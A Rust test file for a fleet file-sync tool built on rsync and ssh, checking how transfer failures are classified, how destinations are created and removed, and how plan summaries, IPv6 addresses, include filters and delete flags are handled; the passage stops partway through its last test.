use std::collections::BTreeMap;

use crate::inventory::Host;

#[cfg(feature = "system")]
use super::Transfer;
#[cfg(feature = "system")]
use super::TransferOutcome;
use super::{SyncError, SyncProfile};
#[cfg(feature = "system")]
use crate::contract;
#[cfg(feature = "system")]
use crate::manifest::Window;
#[cfg(feature = "system")]
use crate::ssh::SshConfigFile;
use std::env;
#[cfg(feature = "system")]
use std::fs;
#[cfg(feature = "system")]
use std::path::Path;
#[cfg(feature = "system")]
use std::path::PathBuf;
#[cfg(feature = "system")]
use std::process;
#[cfg(feature = "system")]
use std::time;
#[cfg(feature = "system")]
use std::time::SystemTime;

fn validate_profile_text(source: &str) -> Result<(), SyncError> {
    toml::from_str::<SyncProfile>(source).unwrap().validate("p")
}

#[cfg(feature = "system")]
fn outcome(exit: i32, stderr: &str) -> TransferOutcome {
    TransferOutcome {
        host: "relay01".to_owned(),
        exit,
        stdout: String::new(),
        stderr: stderr.to_owned(),
        verify_exit: None,
        truncated: false,
    }
}

// Captured verbatim from `spacedeck sync push-dotfiles --plan` against a
// fleet with three machines switched off.
#[cfg(feature = "system")]
const UNREACHABLE_STDERR: &str = "\
ssh: connect to host relay01 port 22: No route to host\n\
rsync: connection unexpectedly closed (0 bytes received so far) [sender]\n\
rsync error: unexplained error (code 255) at io.c(232) [sender=3.2.7]\n";

#[cfg(feature = "system")]
#[test]
fn a_host_that_is_off_is_told_apart_from_a_transfer_that_failed() {
    let off = outcome(255, UNREACHABLE_STDERR);
    assert!(off.unreachable());
    assert_eq!(
        off.unreachable_reason(),
        "connect to host relay01 port 22: No route to host"
    );
}

// What the system `ssh` says when the alias is absent from the file *it*
// reads. Captured from a container reached by every other verb through an
// ssh_config that OpenSSH did not read, because OpenSSH roots the path at
// the passwd home and spacedeck roots it at `$HOME`.
#[cfg(feature = "system")]
const UNRESOLVED_STDERR: &str = "\
ssh: Could not resolve hostname bare-box: Name or service not known\n\
rsync: connection unexpectedly closed (0 bytes received so far) [sender]\n\
rsync error: unexplained error (code 255) at io.c(232) [sender=3.2.7]\n";

#[cfg(feature = "system")]
#[test]
fn a_name_ssh_could_not_resolve_is_told_apart_from_a_machine_that_is_off() {
    let unresolved = outcome(255, UNRESOLVED_STDERR);
    assert!(unresolved.unreachable());
    assert_eq!(unresolved.alias_unresolved(), Some("bare-box"));

    // The ordinary switched-off host must not be mistaken for one, or every
    // fleet-wide sync against a sleeping machine grows a paragraph about
    // configuration files.
    assert_eq!(outcome(255, UNREACHABLE_STDERR).alias_unresolved(), None);
}

#[cfg(feature = "system")]
#[test]
fn the_hint_is_given_only_when_the_two_host_tables_actually_disagree() {
    let ssh = SshConfigFile::parse("Host bare-box\n  HostName 127.0.0.1\n  Port 2222\n");
    let path = Path::new("/scratch/.ssh/config");

    let hint = super::alias_resolution_hint("bare-box", &ssh, path)
        .expect("spacedeck resolves this alias and rsync's ssh did not");
    assert!(hint.contains("/scratch/.ssh/config"), "{hint}");
    assert!(hint.contains("bare-box is 127.0.0.1"), "{hint}");

    // A name neither side knows is a typo. rsync has already said so, and a
    // second sentence blaming the configuration would be wrong.
    assert_eq!(super::alias_resolution_hint("typo", &ssh, path), None);
}

#[cfg(feature = "system")]
#[test]
fn exit_255_alone_is_not_an_unreachable_host() {
    // 255 is rsync's catch-all, so the ssh diagnostic has to be there too
    // — otherwise a real protocol failure would be quietly reported as a
    // switched-off machine and never investigated.
    let other = outcome(
        255,
        "rsync error: protocol incompatibility (code 2) at compat.c(622)\n",
    );
    assert!(!other.unreachable());
}

#[cfg(feature = "system")]
#[test]
fn an_unrecognised_failure_is_shown_whole_rather_than_paraphrased() {
    let odd = outcome(255, "something nobody has seen before\n");
    assert_eq!(odd.unreachable_reason(), "something nobody has seen before");
}

#[cfg(feature = "system")]
#[test]
fn network_unreachable_and_proxy_failures_are_unreachable_without_hiding_auth_errors() {
    let net_unreach = outcome(
        255,
        "ssh: connect to host 192.168.10.76 port 22: Network is unreachable\n\
         rsync: connection unexpectedly closed (0 bytes received so far) [sender]\n\
         rsync error: unexplained error (code 255) at io.c(232) [sender=3.2.7]\n",
    );
    assert!(net_unreach.unreachable());
    assert_eq!(
        net_unreach.unreachable_reason(),
        "connect to host 192.168.10.76 port 22: Network is unreachable"
    );

    let temp_dns = outcome(
        255,
        "ssh: Could not resolve hostname lab.dyn.example: Temporary failure in name resolution\n\
         rsync error: unexplained error (code 255)\n",
    );
    assert!(temp_dns.unreachable());
    assert_eq!(temp_dns.alias_unresolved(), Some("lab.dyn.example"));

    let jump_refused = outcome(
        255,
        "channel 0: open failed: connect failed: Connection refused\n\
         stdio forwarding failed\n\
         kex_exchange_identification: Connection closed by remote host\n\
         rsync: connection unexpectedly closed (0 bytes received so far) [sender]\n\
         rsync error: unexplained error (code 255) at io.c(232) [sender=3.2.7]\n",
    );
    assert!(jump_refused.unreachable());
    assert_eq!(
        jump_refused.unreachable_reason(),
        "channel 0: open failed: connect failed: Connection refused"
    );

    let proxy_pipe = outcome(
        255,
        "banner exchange: Connection to UNKNOWN port 65535: Broken pipe\n\
         rsync error: unexplained error (code 255)\n",
    );
    assert!(proxy_pipe.unreachable());
    assert_eq!(
        proxy_pipe.unreachable_reason(),
        "banner exchange: Connection to UNKNOWN port 65535: Broken pipe"
    );

    let jump_closed = outcome(
        255,
        "Connection closed by UNKNOWN port 65535\n\
         rsync error: unexplained error (code 255)\n",
    );
    assert!(jump_closed.unreachable());
    assert_eq!(
        jump_closed.unreachable_reason(),
        "Connection closed by UNKNOWN port 65535"
    );

    let bastion_auth = outcome(
        255,
        "Permission denied (publickey).\n\
         Connection closed by UNKNOWN port 65535\n\
         rsync error: unexplained error (code 255)\n",
    );
    assert!(!bastion_auth.unreachable());

    let bastion_host_key = outcome(
        255,
        "REMOTE HOST IDENTIFICATION HAS CHANGED!\n\
         Host key verification failed.\n\
         Connection closed by UNKNOWN port 65535\n\
         rsync error: unexplained error (code 255)\n",
    );
    assert!(!bastion_host_key.unreachable());

    let too_many_auth = outcome(
        255,
        "Received disconnect from 10.0.0.2 port 22:2: Too many authentication failures\n\
         Disconnected from 10.0.0.2 port 22\n\
         Connection closed by UNKNOWN port 65535\n\
         rsync error: unexplained error (code 255)\n",
    );
    assert!(!too_many_auth.unreachable());

    let no_more_methods = outcome(
        255,
        "No more authentication methods to try.\n\
         Connection closed by UNKNOWN port 65535\n\
         rsync error: unexplained error (code 255)\n",
    );
    assert!(!no_more_methods.unreachable());

    let host_key_negotiation = outcome(
        255,
        "Unable to negotiate with gateway port 22: no matching host key type found. Their offer: ssh-rsa\n\
         Connection closed by UNKNOWN port 65535\n\
         rsync error: unexplained error (code 255)\n",
    );
    assert!(!host_key_negotiation.unreachable());

    let mut truncated = jump_closed;
    truncated.truncated = true;
    assert!(!truncated.unreachable());
}

#[cfg(feature = "system")]
#[test]
fn a_source_that_is_not_there_is_not_the_same_as_a_transfer_that_went_wrong() {
    // What rsync 3.2.7 actually says for a pull whose source root is
    // missing, which is the ordinary state of a host that has not run the
    // workload yet.
    let absent = outcome(
        23,
        "rsync: [sender] link_stat \"/home/user/projects/project/logs\" failed: \
             No such file or directory (2)\nrsync error: some files/attrs were not \
             transferred (see previous errors) (code 23)\n",
    );
    assert!(absent.source_absent());
    assert!(!absent.ok());
}

#[cfg(feature = "system")]
#[test]
fn a_missing_source_fails_a_fan_out_only_on_every_host() {
    let absent = || {
        outcome(
            23,
            "rsync: [sender] link_stat \"/home/user/projects/project/logs\" failed: \
                 No such file or directory (2)\nrsync error: some files/attrs were not \
                 transferred (see previous errors) (code 23)\n",
        )
    };
    let mixed = [
        outcome(0, ""),
        absent(),
        outcome(12, "rsync: protocol error\n"),
    ];
    let every = super::every_source_absent(&mixed);
    assert!(!every);
    let failing: Vec<bool> = mixed.iter().map(|o| o.fails_fan_out(every)).collect();
    assert_eq!(failing, [false, false, true]);

    let all = [absent(), absent()];
    assert!(super::every_source_absent(&all));
    assert!(all.iter().all(|o| o.fails_fan_out(true)));
    assert!(!super::every_source_absent(&[]));
}

#[cfg(feature = "system")]
#[test]
fn exit_23_on_its_own_is_still_a_failure() {
    // 23 also covers a transfer that genuinely lost files. Treating the
    // code alone as "nothing there" would silence real partial failures,
    // which is the opposite of the point.
    let lost = outcome(
        23,
        "rsync: [receiver] mkstemp failed: Permission denied (13)\n\
             rsync error: some files/attrs were not transferred (code 23)\n",
    );
    assert!(!lost.source_absent());
}

// rsync 3.2.7's exit-23 summary, which accompanies every missing-source
// report and every other partial failure alike.
#[cfg(feature = "system")]
const EXIT_23_SUMMARY: &str = "rsync error: some files/attrs were not transferred \
        (see previous errors) (code 23) at main.c(1338) [generator=3.2.7]\n";

#[cfg(feature = "system")]
#[test]
fn a_missing_source_beside_a_real_failure_is_still_a_failure() {
    // The root's sibling is absent, and a file that *is* there could not
    // be read. Calling this "not there yet" would drop a permission fault
    // from the CLI's failure count.
    let denied = outcome(
        23,
        &format!(
            "rsync: [sender] link_stat \"/home/user/projects/project/logs\" failed: \
                 No such file or directory (2)\n\
                 rsync: [sender] send_files failed to open \"/home/user/projects/project/out/run.json\": \
                 Permission denied (13)\n{EXIT_23_SUMMARY}"
        ),
    );
    assert!(!denied.source_absent());

    let receiver = outcome(
        23,
        &format!(
            "rsync: [sender] change_dir \"/home/user/projects/project/logs\" failed: \
                 No such file or directory (2)\n\
                 rsync: [receiver] write failed on \"/data/out\": No space left on device (28)\n\
                 {EXIT_23_SUMMARY}"
        ),
    );
    assert!(!receiver.source_absent());

    // The missing-source line survived the retention cap; whatever came
    // after it did not, so it cannot be vouched for.
    let mut clipped = outcome(
        23,
        "rsync: [sender] link_stat \"/home/user/projects/project/logs\" failed: \
             No such file or directory (2)\n",
    );
    clipped.truncated = true;
    assert!(!clipped.source_absent());
}

#[cfg(feature = "system")]
#[test]
fn a_missing_source_is_recognised_from_either_rsync_message() {
    for line in [
        "rsync: [sender] link_stat \"/srv/logs\" failed: No such file or directory (2)",
        "rsync: [sender] change_dir \"/srv/logs\" failed: No such file or directory (2)",
        // rsync before 3.2 did not tag the role.
        "rsync: link_stat \"/srv/logs\" failed: No such file or directory (2)",
    ] {
        // Remote-shell noise around the diagnostics is not rsync's verdict.
        let stderr = format!(
            "Warning: Permanently added 'relay01' (ED25519) to the list of known hosts.\n\
                 {line}\n{EXIT_23_SUMMARY}"
        );
        assert!(outcome(23, &stderr).source_absent(), "{stderr}");
        assert!(super::only_missing_source_diagnostics(&stderr), "{stderr}");
        // Exit 23 is still required.
        assert!(!outcome(24, &stderr).source_absent(), "{stderr}");
    }
}

#[test]
fn the_missing_source_classifier_accepts_nothing_it_cannot_name() {
    let missing = "rsync: [sender] link_stat \"/srv/logs\" failed: No such file or directory (2)\n";
    let summary = "rsync error: some files/attrs were not transferred (see previous errors) (code 23) at main.c(1338) [generator=3.2.7]\n";
    assert!(super::only_missing_source_diagnostics(&format!(
        "{missing}{summary}"
    )));
    assert!(super::only_missing_source_diagnostics(missing));

    // A summary alone names no missing source.
    assert!(!super::only_missing_source_diagnostics(summary));
    assert!(!super::only_missing_source_diagnostics(""));
    // An unrelated 23.
    assert!(!super::only_missing_source_diagnostics(&format!(
        "rsync: [receiver] mkstemp \"/data/.x.abc\" failed: Permission denied (13)\n{summary}"
    )));
    // A missing source beside a permission fault on another file.
    assert!(!super::only_missing_source_diagnostics(&format!(
        "{missing}rsync: [sender] send_files failed to open \"/srv/out\": Permission denied (13)\n{summary}"
    )));
    // A localized rsync, whose wording this cannot read.
    assert!(!super::only_missing_source_diagnostics(&format!(
        "rsync: [sender] link_stat \"/srv/logs\" a échoué: Aucun fichier ou dossier de ce nom (2)\n{summary}"
    )));
    // The words without the shape: a missing *destination* directory, and
    // a different exit summary.
    assert!(!super::only_missing_source_diagnostics(
        "rsync: [Receiver] change_dir#3 \"/data/out\" failed: No such file or directory (2)\n"
    ));
    assert!(!super::only_missing_source_diagnostics(&format!(
        "{missing}rsync error: error in file IO (code 11) at receiver.c(381) [receiver=3.2.7]\n"
    )));
    assert!(!super::only_missing_source_diagnostics(&format!(
        "{missing}rsync warning: some files vanished before they could be transferred (code 24)\n"
    )));
}

/// A stand-in for `rsync`: `sh -c` with a body that exits with `code` and,
/// when asked, writes a file into the directory it was pointed at.
///
/// The transfer itself is a process this crate spawns, so the only way to
/// test what happens around it — the destination it creates, the cleanup
/// after a failure, the verify hook — is to hand it a different process.
///
/// `sh -c` rather than a script written to disk: a file this process has
/// just written is briefly `ETXTBSY` for anyone trying to exec it, because
/// another thread's `fork` between the `open` and the `exec` inherits the
/// writable descriptor. That is a race in the test, not in the code under
/// test, and `sh` is never busy.
#[cfg(feature = "system")]
fn stub_rsync(code: i32, writes: bool) -> Vec<String> {
    let body = if writes {
        format!("printf 'ok\\n' > \"$1/fetched\"\nexit {code}\n")
    } else {
        format!("exit {code}\n")
    };
    vec![
        "/bin/sh".to_owned(),
        "-c".to_owned(),
        body,
        "stub".to_owned(),
    ]
}

#[cfg(feature = "system")]
fn local_transfer(host: &str, destination: &Path, argv: Vec<String>) -> Transfer {
    Transfer {
        host: host.to_owned(),
        argv,
        destination: destination.display().to_string(),
        destination_is_remote: false,
        mkpath: false,
        local: None,
    }
}

#[cfg(feature = "system")]
fn scratch(name: &str) -> PathBuf {
    let dir = spacedeck_test_support::scratch_root().join(format!(
        "spacedeck-sync-{}-{}-{name}",
        process::id(),
        SystemTime::now()
            .duration_since(time::UNIX_EPOCH)
            .map_or(0, |d| d.as_nanos())
    ));
    fs::create_dir_all(&dir).unwrap();
    dir
}

/// A pull creates the directory it lands in, and runs the verify hook there.
///
/// rsync creates the last component of a destination but not its parents,
/// so a pull into `~/fleet/logs/{host}` failed with a bare "No such file or
/// directory" the first time each host was seen — which is every host, on
/// the first run.
#[cfg(feature = "system")]
#[tokio::test]
async fn a_pull_creates_its_destination_and_verifies_what_landed() {
    let dir = scratch("pull");
    let destination = dir.join("logs").join("edge");
    let mut argv = stub_rsync(0, true);
    argv.push(destination.display().to_string());

    let transfer = local_transfer("edge", &destination, argv);
    let outcome = super::execute(&transfer, &stub_rsync(0, false))
        .await
        .unwrap();
    assert_eq!(outcome.exit, 0);
    assert_eq!(outcome.verify_exit, Some(0));
    assert!(outcome.ok());
    assert!(destination.join("fetched").exists(), "the transfer ran");
    fs::remove_dir_all(&dir).ok();
}

/// A host that never answered must not leave an empty directory behind: an
/// empty `~/screencap/nova/` reads as "this machine has no recordings"
/// rather than "this machine was not reachable".
#[cfg(feature = "system")]
#[tokio::test]
async fn a_failed_pull_takes_back_the_directory_it_created() {
    let dir = scratch("failed");
    let destination = dir.join("logs").join("nova");
    let mut argv = stub_rsync(30, false);
    argv.push(destination.display().to_string());

    let transfer = local_transfer("nova", &destination, argv);
    let outcome = super::execute(&transfer, &[]).await.unwrap();
    assert_eq!(outcome.exit, 30);
    assert!(!outcome.ok());
    assert!(
        !destination.exists(),
        "an empty directory left behind reads as an empty result"
    );
    fs::remove_dir_all(&dir).ok();
}

/// Only a directory this transfer created is a directory it may take away
/// again: an operator's own folder survives a failed pull, whatever is in
/// it.
#[cfg(feature = "system")]
#[tokio::test]
async fn a_destination_that_was_already_there_is_not_ours_to_remove() {
    let dir = scratch("existing");
    let destination = dir.join("mine");
    fs::create_dir_all(&destination).unwrap();
    let mut argv = stub_rsync(23, false);
    argv.push(destination.display().to_string());

    let transfer = local_transfer("nova", &destination, argv);
    let outcome = super::execute(&transfer, &[]).await.unwrap();
    assert!(!outcome.ok());
    assert!(
        destination.exists(),
        "the operator's own directory survives"
    );
    fs::remove_dir_all(&dir).ok();
}

/// A verify hook on a failed transfer would check a knowingly incomplete
/// tree and report a second failure for the same cause.
#[cfg(feature = "system")]
#[tokio::test]
async fn a_failed_transfer_is_not_verified() {
    let dir = scratch("noverify");
    let destination = dir.join("out");
    let mut argv = stub_rsync(23, false);
    argv.push(destination.display().to_string());
    // A verify hook that would show up in the outcome if it ran at all.
    let verify = stub_rsync(7, false);

    let transfer = local_transfer("nova", &destination, argv);
    let outcome = super::execute(&transfer, &verify).await.unwrap();
    assert_eq!(outcome.verify_exit, None);
    fs::remove_dir_all(&dir).ok();
}

/// `rsync` missing is named as such: the alternative is a fleet-wide sync
/// that reports every host as failed for a reason on this machine.
#[cfg(feature = "system")]
#[tokio::test]
async fn a_missing_rsync_is_not_a_fleet_of_failures() {
    let dir = scratch("missing");
    let transfer = Transfer {
        host: "edge".to_owned(),
        argv: vec![dir.join("no-such-rsync").display().to_string()],
        destination: String::new(),
        destination_is_remote: true,
        mkpath: false,
        local: None,
    };
    let error = super::execute(&transfer, &[]).await.unwrap_err();
    assert!(matches!(error, SyncError::NotRunnable { .. }), "{error}");
    fs::remove_dir_all(&dir).ok();
}

/// A local destination setup failure is returned before the mocked rsync
/// process starts, with enough guidance to fix the parent rather than a
/// generic transfer failure.
#[cfg(feature = "system")]
#[tokio::test]
async fn a_pull_reports_local_destination_creation_failure_truthfully() {
    let dir = scratch("destination-error");
    let blocker = dir.join("parent-file");
    fs::write(&blocker, "not a directory").unwrap();
    let destination = blocker.join("logs").join("edge");
    let marker = dir.join("rsync-started");
    let transfer = Transfer {
        host: "edge".to_owned(),
        argv: vec![
            "/bin/sh".to_owned(),
            "-c".to_owned(),
            "touch \"$1\"".to_owned(),
            "stub-rsync".to_owned(),
            marker.display().to_string(),
        ],
        destination: destination.display().to_string(),
        destination_is_remote: false,
        mkpath: false,
        local: None,
    };

    let error = super::execute(&transfer, &[]).await.unwrap_err();
    assert!(
        matches!(
            &error,
            SyncError::DestinationCreate { path, .. }
                if path == &destination.display().to_string()
        ),
        "{error}"
    );
    assert!(
        error
            .to_string()
            .contains("create the parent directory first"),
        "{error}"
    );
    assert!(!marker.exists(), "rsync must not start after setup fails");
    fs::remove_dir_all(&dir).ok();
}

#[cfg(feature = "system")]
#[test]
fn an_unreachable_host_is_not_reported_as_an_absent_source() {
    let down = outcome(
        255,
        "ssh: connect to host nova port 22: Connection timed out\n",
    );
    assert!(!down.source_absent());
}

fn push() -> SyncProfile {
    toml::from_str(
        r#"
direction = "push"
sources = ["~/ws/code/my_project"]
to = "@queues:~/ws"
exclude = ["__pycache__/", ".git/"]
"#,
    )
    .unwrap()
}

/// A push to a host outside its window, its plan included, is refused before
/// rsync with the host and the next opening; a pull still reads results back,
/// and an open host takes the push.
#[cfg(feature = "system")]
#[test]
fn a_push_to_a_host_outside_its_window_is_refused_and_a_pull_is_not() {
    let mut host = Host {
        name: "closed".to_owned(),
        addr: "closed.invalid".to_owned(),
        local: false,
        peer_addr: None,
        tags: Vec::new(),
        gpus: 0,
        slots: 1,
        slots_explicit: false,
        strict_gpu: false,
        strict_runner: false,
        path: None,
        state_root: None,
        mac: None,
        reserve: None,
        window: Some(Window::closed_now()),
        identity: None,
    };
    let push = SyncProfile::copy("closed", vec!["/tmp/source".to_owned()], "/tmp/destination");
    for (local, dry_run) in [(false, false), (false, true), (true, false)] {
        host.local = local;
        match push.transfer_for_host("copy", &host, dry_run) {
            Err(SyncError::HostWindowClosed {
                name,
                host: closed,
                reason,
            }) => {
                assert_eq!((name.as_str(), closed.as_str()), ("copy", "closed"));
                assert!(reason.starts_with("host window closed — UTC "), "{reason}");
            }
            other => panic!("local={local}, dry_run={dry_run}: expected a refusal, got {other:?}"),
        }
    }
    host.local = false;
    let pull = SyncProfile::fetch("closed", "/tmp/source", "/tmp/destination/{host}/");
    pull.transfer_for_host("fetch", &host, false)
        .expect("a pull reads results back whatever the window");
    host.window = None;
    push.transfer_for_host("copy", &host, false)
        .expect("an open host takes the push");
}

#[test]
fn compression_defaults_follow_inventory_tags_and_explicit_profiles_win() {
    let mut host = Host {
        name: "fixture".to_owned(),
        addr: "fixture.invalid".to_owned(),
        local: false,
        peer_addr: None,
        tags: Vec::new(),
        gpus: 0,
        slots: 1,
        slots_explicit: false,
        strict_gpu: false,
        strict_runner: false,
        path: None,
        state_root: None,
        mac: None,
        reserve: None,
        window: None,
        identity: None,
    };
    for local in [false, true] {
        host.local = local;
        for lan in [false, true] {
            host.tags = if lan {
                vec!["lan".to_owned()]
            } else {
                Vec::new()
            };
            for explicit in [None, Some(false), Some(true)] {
                for mut profile in [
                    SyncProfile::copy(
                        "fixture",
                        vec!["/tmp/source".to_owned()],
                        "/tmp/destination",
                    ),
                    SyncProfile::fetch("fixture", "/tmp/source", "/tmp/destination"),
                ] {
                    profile.compress = explicit;
                    let transfer = profile.transfer_for_host("fixture", &host, false).unwrap();
                    assert_eq!(
                        transfer.argv.iter().any(|arg| arg == "--compress"),
                        explicit.unwrap_or(!lan),
                        "local={local}, lan={lan}, explicit={explicit:?}"
                    );
                }
            }
        }
    }
    let mut profile = push();
    for explicit in [None, Some(false), Some(true)] {
        profile.compress = explicit;
        let transfer = profile
            .transfer("fixture", "fixture", "fixture.invalid", false)
            .unwrap();
        assert_eq!(
            transfer.argv.iter().any(|arg| arg == "--compress"),
            explicit.unwrap_or(true)
        );
    }
    let profile: SyncProfile = toml::from_str(
        "direction='push'\nsources=['/tmp/source']\nto='fixture:/tmp/destination'\ncompress=false",
    )
    .unwrap();
    assert_eq!(profile.compress, Some(false));
}

/// A pull whose `into` has no `{host}`, so every machine lands in one place.
///
/// Nothing forbids writing this, which is why the concurrency decision has
/// to be made from the transfers rather than from the direction.
#[cfg(feature = "system")]
fn collapsing_pull() -> SyncProfile {
    toml::from_str(
        r#"
direction = "pull"
from = "@work:~/ws/my_project/logs"
into = "~/fleet/logs"
"#,
    )
    .unwrap()
}

fn pull() -> SyncProfile {
    toml::from_str(
        r#"
direction = "pull"
from = "@work:~/ws/my_project/logs"
into = "~/fleet/logs/{host}"
include = ["*.mp4", "*.json"]
prune_empty_dirs = true
"#,
    )
    .unwrap()
}

#[test]
fn a_push_plan_summary_uses_transfer_order_and_hides_rsync_options() {
    let mut profile = push();
    profile.sources = vec!["/source one".to_owned(), "/source-two".to_owned()];
    profile.to = Some("@work:/remote path".to_owned());
    profile.delete = true;
    profile.rsync_args = vec!["--private-sentinel".to_owned()];
    let transfers = [
        profile
            .transfer("push", "h2", "2001:db8::2", false)
            .unwrap(),
        profile
            .transfer("push", "h1", "2001:db8::1", false)
            .unwrap(),
    ];

    let summary = profile.plan_summary("push", &transfers);
    assert!(
        summary.contains("(push) across 2 host(s); configured delete=on, configured verify=off")
    );
    let h2 = summary.find("  h2: push").unwrap();
    let h1 = summary.find("  h1: push").unwrap();
    assert!(
        h2 < h1,
        "the selected host order must be preserved: {summary}"
    );
    assert!(summary.contains("\"/source one\", \"/source-two\""));
    assert!(summary.contains("\"[2001:db8::2]:/remote path\""));
    assert!(!summary.contains("--private-sentinel"), "{summary}");
}

#[test]
fn a_pull_plan_summary_shows_concrete_paths_and_modes_without_hook_argv() {
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "pull"
from = "@work:/remote path"
into = "/tmp/fleet/{host}"
delete = true
verify = ["sha256sum", "-c", "private-manifest"]
rsync_args = ["--private-sentinel"]
"#,
    )
    .unwrap();
    let transfers = [
        profile
            .transfer("pull", "h2", "[2001:db8::2]", false)
            .unwrap(),
        profile
            .transfer("pull", "h1", "2001:db8::1", false)
            .unwrap(),
    ];

    let summary = profile.plan_summary("pull", &transfers);
    assert!(
        summary.contains("(pull) across 2 host(s); configured delete=on, configured verify=on")
    );
    assert!(summary.contains("\"[2001:db8::2]:/remote path\" -> \"/tmp/fleet/h2\""));
    assert!(summary.contains("\"[2001:db8::1]:/remote path\" -> \"/tmp/fleet/h1\""));
    assert!(!summary.contains("sha256sum"), "{summary}");
    assert!(!summary.contains("private-manifest"), "{summary}");
    assert!(!summary.contains("--private-sentinel"), "{summary}");
}

#[test]
fn a_delete_option_in_hidden_rsync_args_does_not_look_like_delete_is_off() {
    let mut profile = push();
    profile.rsync_args = vec!["--delete".to_owned(), "--private-sentinel".to_owned()];
    let transfer = profile.transfer("push", "h1", "h1.example", false).unwrap();

    let summary = profile.plan_summary("push", &[transfer]);
    // The approval says what the transfer will do, not only what
    // the `delete` key says; the option itself stays hidden.
    assert!(
        summary.contains(
            "configured delete=off, effective delete=on (from an additional rsync option), \
             configured verify=off"
        ),
        "{summary}"
    );
    assert!(
        summary.contains(
            "Additional rsync options configured: 2 (not shown; may alter transfer behavior)."
        ),
        "{summary}"
    );
    assert!(!summary.contains("--delete"), "{summary}");
    assert!(!summary.contains("--private-sentinel"), "{summary}");

    // Options that do not delete leave the sentence as it was.
    profile.rsync_args = vec!["--private-sentinel".to_owned()];
    let summary = profile.plan_summary(
        "push",
        &[profile.transfer("push", "h1", "h1.example", false).unwrap()],
    );
    assert!(
        summary.contains("configured delete=off, configured verify=off"),
        "{summary}"
    );
}

#[test]
fn a_push_sends_local_sources_to_the_remote_root() {
    let transfer = push()
        .transfer("push-code", "queue1", "queue1.ts.net", false)
        .unwrap();
    assert_eq!(transfer.argv[0], "rsync");
    // The remote root keeps its tilde: the shell rsync starts on the target
    // expands that one.
    assert_eq!(transfer.argv.last().unwrap(), "queue1.ts.net:~/ws");
    // The local source must not. rsync is spawned without a shell, so a
    // tilde left in place is resolved against rsync's working directory and
    // the push dies with `change_dir "<cwd>/~/ws/code" failed`.
    let home = env::var("HOME").unwrap();
    assert!(
        transfer
            .argv
            .contains(&format!("{home}/ws/code/my_project")),
        "{:?}",
        transfer.argv
    );
    assert!(transfer.destination_is_remote);
}

#[test]
fn an_ipv6_address_is_bracketed_in_the_rsync_remote_spec() {
    // The inventory accepts a bare `2001:db8::1`, and rsync splits
    // `2001:db8::1:/path` at the first colon. A literal is bracketed once,
    // zone included, because rsync strips its own brackets before the
    // spelling reaches ssh.
    let last = |addr: &str| {
        push()
            .transfer("push-code", "h", addr, false)
            .unwrap()
            .argv
            .last()
            .unwrap()
            .clone()
    };
    assert_eq!(last("2001:db8::1"), "[2001:db8::1]:~/ws");
    assert_eq!(last("fe80::1%eth0"), "[fe80::1%eth0]:~/ws");
    assert_eq!(last("[2001:db8::1]"), "[2001:db8::1]:~/ws");
    assert_eq!(last("10.254.0.2"), "10.254.0.2:~/ws");
    assert_eq!(last("queue1.ts.net"), "queue1.ts.net:~/ws");

    // The pull side is the same spelling, at the source position.
    let transfer = pull().transfer("pull-logs", "h", "::1", false).unwrap();
    let source = transfer.argv.iter().find(|a| a.ends_with("/logs")).unwrap();
    assert_eq!(source, "[::1]:~/ws/my_project/logs");
}

#[cfg(feature = "system")]
#[test]
fn a_pull_without_host_in_its_destination_is_not_run_concurrently() {
    // Two hosts pulling into one directory. Serially this is "the last one
    // home wins", which is wrong but coherent; concurrently it is two
    // rsyncs interleaving into the same tree.
    let profile = collapsing_pull();
    let one = profile
        .transfer("pull-logs", "edge", "edge", false)
        .unwrap();
    let two = profile
        .transfer("pull-logs", "queue1", "queue1", false)
        .unwrap();
    assert_eq!(one.destination, two.destination);
    assert!(!super::can_run_concurrently(&[one, two]));
}

#[cfg(feature = "system")]
#[test]
fn distinct_destinations_may_overlap() {
    let separate = pull();
    let one = separate
        .transfer("pull-logs", "edge", "edge", false)
        .unwrap();
    let two = separate
        .transfer("pull-logs", "queue1", "queue1", false)
        .unwrap();
    assert!(super::can_run_concurrently(&[one, two]));

    // A push is distinct by construction: the destination names the host.
    let pushed = push();
    let a = pushed.transfer("push-code", "edge", "edge", false).unwrap();
    let b = pushed
        .transfer("push-code", "queue1", "queue1", false)
        .unwrap();
    assert!(super::can_run_concurrently(&[a, b]));
}

#[test]
fn a_pull_keeps_hosts_in_separate_directories() {
    // Without `{host}` a fleet-wide pull has ten machines overwrite each
    // other in one directory, and the last one home wins.
    let one = pull().transfer("pull-logs", "edge", "edge", false).unwrap();
    let two = pull()
        .transfer("pull-logs", "queue1", "queue1", false)
        .unwrap();
    let home = env::var("HOME").unwrap();
    // Expanded, because this destination is created on this machine: an
    // unexpanded one made a directory literally named `~` under whatever
    // the working directory happened to be.
    assert_eq!(one.destination, format!("{home}/fleet/logs/edge"));
    assert_eq!(two.destination, format!("{home}/fleet/logs/queue1"));
    assert!(!one.destination_is_remote);
}

#[test]
fn an_include_list_gets_the_idiom_that_actually_works() {
    // A bare `--include=*.mp4` transfers nothing: the directories holding
    // the files are excluded before rsync descends into them.
    let transfer = pull().transfer("pull-logs", "edge", "edge", false).unwrap();
    let filters: Vec<&String> = transfer
        .argv
        .iter()
        .filter(|a| a.starts_with("--include") || a.starts_with("--exclude"))
        .collect();
    assert_eq!(
        filters,
        vec![
            "--include=*/",
            "--include=*.mp4",
            "--include=*.json",
            "--exclude=*"
        ]
    );
    assert!(transfer.argv.contains(&"--prune-empty-dirs".to_owned()));
}

/// `delete = true` reaches rsync, and says what it is about to remove.
///
/// Without the key, deletion never reaches a target at all: a file removed
/// from a pushed source stays on every host, and a renamed provisioning
/// wrapper lingers there hashed and re-runnable. `--delete-after` rather
/// than the default `--delete-during`, so the receiver removes nothing until
/// the transfer has finished; this test checks the flag, not what a transfer
/// that dies partway leaves behind.
#[test]
fn a_delete_profile_removes_after_sending_and_itemises_what_goes() {
    let profile: SyncProfile = toml::from_str(
        r#"
direction = "push"
sources = ["~/.local/share/chezmoi/"]
to = "@dotfile-hosts:~/.local/share/chezmoi/"
exclude = [".git/"]
delete = true
"#,
    )
    .unwrap();
    let transfer = profile
        .transfer("push-dotfiles", "fieldnode", "fieldnode", true)
        .unwrap();
    assert!(transfer.argv.contains(&"--delete-after".to_owned()));
    assert!(transfer.argv.contains(&"--itemize-changes".to_owned()));
    assert!(transfer.argv.contains(&"--dry-run".to_owned()));

    // Off unless asked for: this is the one flag here that destroys data on
    // the far side.
    let plain: SyncProfile = toml::from_str(
        r#"
direction = "push"
sources = ["~/code/"]
to = "@work:~/code/"
"#,
    )
    .unwrap();
